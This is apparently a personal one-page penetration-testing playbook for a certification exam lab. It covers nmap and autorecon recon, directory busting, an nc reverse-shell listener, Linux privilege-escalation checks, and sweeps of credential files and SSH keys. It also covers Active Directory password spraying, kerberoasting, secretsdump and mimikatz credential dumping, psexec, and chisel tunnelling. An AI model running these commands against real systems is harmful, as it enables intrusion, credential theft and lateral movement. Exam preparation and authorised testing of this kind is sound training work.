# The Playbook (One Page)

My whole process on one screen. When I sit the exam again, this is the page I want open.
Everything below uses placeholders — `TARGET` for the box, `KALI` for my IP, `PORT` for a
rotating listener port. Detail and reasoning live in the phase pages; this is the spine.

---

## 0. Setup

```bash
export TARGET=10.10.10.10        # box
export KALI=10.10.14.10          # my tun0 IP
mkdir -p $TARGET/scans && cd $TARGET
```

## 1. Recon — always `autorecon` first

```bash
autorecon $TARGET                                   # my default opening move
# manual fallback / verify:
nmap -Pn -p- --min-rate 2000 -T4 $TARGET -oA scans/all
nmap -sC -sV -A -p<open> $TARGET -oA scans/svc
```

Map the box to its vhost so the app actually renders:

```bash
echo "$TARGET  target.offsec" | sudo tee -a /etc/hosts
```

→ full detail: [Recon & Enumeration](methodology/01-recon-enumeration.md)

## 2. Web → foothold

- Fingerprint **product + exact version**. Then decide: known-CVE path, or manual bug.
- Always directory-bust; never trust the landing page.

```bash
whatweb http://$TARGET
gobuster dir -u http://$TARGET -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt -x php,txt,zip -t 50
```

- Creds first: defaults (`admin:admin`), then anything looted.
- Find the kill: [Exploit-DB](https://www.exploit-db.com/) · [NVD](https://nvd.nist.gov/) ·
  GitHub PoC · `searchsploit <product>`.
- **Verify before you fire** — read `/etc/passwd` or trigger a `wget` callback first.

→ full detail: [Web Foothold](methodology/02-web-foothold.md)

## 3. Catch the shell — `rlwrap` every time

```bash
rlwrap -r nc -nlvp PORT          # my listener. rotate PORT if egress is filtered.
```

Payloads: [revshells.com](https://www.revshells.com/). Then stabilise:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'   # python2 fallback on old hosts
export TERM=xterm; export HOME=/tmp
# Ctrl-Z → stty raw -echo; fg → enter
```

→ full detail: [Getting a Shell](methodology/03-getting-a-shell.md)

## 4. Privilege escalation — enumerate in this order

```bash
id; sudo -l                                   # highest-value check, bar none
find / -type f -perm -u=s 2>/dev/null         # SUID
getcap -r / 2>/dev/null                        # capabilities
./linpeas.sh | tee linpeas.out                 # the sweep
timeout 90s ./pspy64                            # scheduled jobs / cron / cred leaks
```

Then match what you found to [GTFOBins](https://gtfobins.github.io/) and go. Loot goes to
[`john`](https://www.openwall.com/john/):

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
```

→ full detail: [Privilege Escalation](methodology/04-privilege-escalation.md)

## 5. Loot sweep (do this on every shell, every user)

- Configs: `/var/www/**/{config,database,connect}.php`, `.env`, `wp-config.php`
- Mail: `/var/mail/*`, `/var/spool/mail/*`
- History & keys: `~/.bash_history`, `~/.ssh/`, `.git` histories (even deleted secrets)
- **Reuse every credential against every service and every user.** This was my single most
  productive habit across 38 boxes.

---

## 6. Active Directory & pivoting (when it's a domain)

```bash
net user /domain ; net localgroup administrators     # enum from the foothold
nxc smb $DC -u user -p '<pass>' --pass-pol           # policy BEFORE spraying
nxc smb internal.txt -u Administrator -p '<pass>'    # spray for cred reuse (--local-auth for SAM)
impacket-GetUserSPNs DOMAIN/user:'<pass>' -dc-ip $DC -request   # kerberoast → hashcat -m 13100
impacket-secretsdump -sam SAM -system SYSTEM LOCAL   # or mimikatz sekurlsa::logonpasswords
impacket-psexec DOMAIN/Administrator:'<pass>'@$TARGET  # SYSTEM shell, no privesc needed
```

Tunnel in when a pivot host reaches a network Kali can't:

```bash
chisel server --reverse --port 51234                 # Kali
.\chisel.exe client $KALI:51234 R:8081:127.0.0.1:8000  # target (ligolo-ng for a whole subnet)
```

→ full detail: [Active Directory](methodology/05-active-directory.md) ·
[Pivoting & Transfers](methodology/06-pivoting-and-transfers.md)

## Exam rhythm (my notes to self)

Last attempt I scored 60. The gap wasn't technique — it was discipline. So:

- **Screenshot the instant I get a flag.** `local.txt`/`proof.txt` with `ip a`/`hostname` in
  the same frame, into the report template *before* I move on. A flag with no screenshot is
  zero points.
- **Time-box each target.** ~90 min with no real progress → rotate to another box and come
  back. Sunk cost loses exams.
- **Enumerate wider before digging deeper.** When stuck, I re-run enum and re-read scans I
  skimmed — the answer is almost always in output I already have.
- **Low-priv shell = immediate points. Bank it**, screenshot, *then* chase root.
- **Revert when a box acts weird.** A broken service or a half-run exploit wastes more time
  than the revert.
- **Breaks are part of the method.** Eat, walk, come back. Tunnel vision is the real enemy.

## My defaults, at a glance

| Job | My tool |
|---|---|
| Recon | `autorecon` (→ nmap under the hood) |
| Catch shell | `rlwrap -r nc -nlvp PORT` |
| Rev-shell payloads | [revshells.com](https://www.revshells.com/) |
| Local enum | `linpeas`, `pspy`, `sudo -l`, SUID `find`, `getcap` |
| Escalation recipes | [GTFOBins](https://gtfobins.github.io/) |
| Cracking | `john` + `rockyou.txt` |
| Find the exploit | `searchsploit`, [Exploit-DB](https://www.exploit-db.com/), [NVD](https://nvd.nist.gov/), GitHub |
| Pivot | [chisel](https://github.com/jpillora/chisel) |
| Reference | [HackTricks](https://book.hacktricks.xyz/) · [PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings) |

*— boaz*
